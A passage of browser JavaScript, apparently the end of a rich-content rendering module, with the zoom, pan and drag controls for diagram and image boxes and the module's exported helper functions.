      const on = box.classList.toggle('mmz-on'), what = box.classList.contains('rimgbox') ? 'image' : 'diagram';
      btn.setAttribute('aria-expanded', on);
      btn.innerHTML = ic(on ? 'x' : 'zoom');
      btn.title = on ? `Done: back to the whole ${what}` : `Zoom into this ${what}`;
      if (!on) mmZoom(box, 1);
      else mmState(box);
      return;
    }
    if (a === 'in' || a === 'out') { mmZoom(box, (+box.dataset.k || 1) * (a === 'in' ? MMZ_STEP : 1 / MMZ_STEP)); return; }
    if (a === 'fit') { mmZoom(box, 1); return; }
    if (MM_DIR[a]) {
      if (mmHold.done) { mmHold.done = false; return; }
      mmMove(box, a, 0.5, true);
    }
  }

  document.addEventListener('pointerdown', (e) => {
    const b = e.target.closest && e.target.closest('.mm-bar [data-mmz]');
    if (!b || !MM_DIR[b.dataset.mmz] || b.disabled) return;
    const box = b.closest('.mermaid-box,.rimgbox'), d = b.dataset.mmz;
    mmHoldEnd();
    mmHold.done = false;
    mmHold.t = setTimeout(() => {
      mmHold.done = true;
      mmHold.iv = setInterval(() => { if (b.disabled) return mmHoldEnd(); mmMove(box, d, 0.04, false); }, 30);
    }, 350);
  });
  ['pointerup', 'pointercancel', 'blur'].forEach((t) => addEventListener(t, mmHoldEnd, true));
  document.addEventListener('pointerdown', (e) => {
    const v = e.target.closest && e.target.closest('.mermaid-box[data-k] .mm-view,.rimgbox[data-k] .mm-view');
    if (!v || e.button > 0) return;
    e.preventDefault();
    v.classList.add('mm-drag');
    let x = e.clientX, y = e.clientY;
    try { v.setPointerCapture(e.pointerId); } catch (_) {}
    const z = v.getBoundingClientRect().width / v.clientWidth || 1;
    const mv = (ev) => { v.scrollLeft -= (ev.clientX - x) / z; v.scrollTop -= (ev.clientY - y) / z; x = ev.clientX; y = ev.clientY; };
    const up = () => { v.classList.remove('mm-drag'); v.removeEventListener('pointermove', mv); v.removeEventListener('pointerup', up); v.removeEventListener('pointercancel', up); };
    v.addEventListener('pointermove', mv);
    v.addEventListener('pointerup', up);
    v.addEventListener('pointercancel', up);
  });
  document.addEventListener('pointerleave', (e) => { if (e.target.closest && e.target.closest('.mm-bar [data-mmz]')) mmHoldEnd(); }, true);
  document.addEventListener('scroll', (e) => { const v = e.target; if (v.classList && v.classList.contains('mm-view')) mmState(v.closest('.mermaid-box,.rimgbox')); }, true);

  return {
    purifyNoRemote,
    renderRich,
    renderMathText,
    openDetailsFor,
    hydrateRich,
    loadMath,
    loadMermaid,
    mermaidTheme,
    mermaidSrc,
    isMermaidOk: () => mermaidOk,
    mmAct,
    openSide,
    closeSide,
    closeFloatPeek: () => (floatDrawer ? floatDrawer.closeIfPeek() : false),
    floatVisible: () => (floatDrawer ? floatDrawer.isVisible() : false),
    setFloatVisible: (on, openNow) => { if (floatDrawer) floatDrawer.setVisible(on, openNow); },
    syncFloatConv: () => { if (floatDrawer) floatDrawer.syncConv(); },
    widgetsIdle: () => widgets.idle(),
  };
}
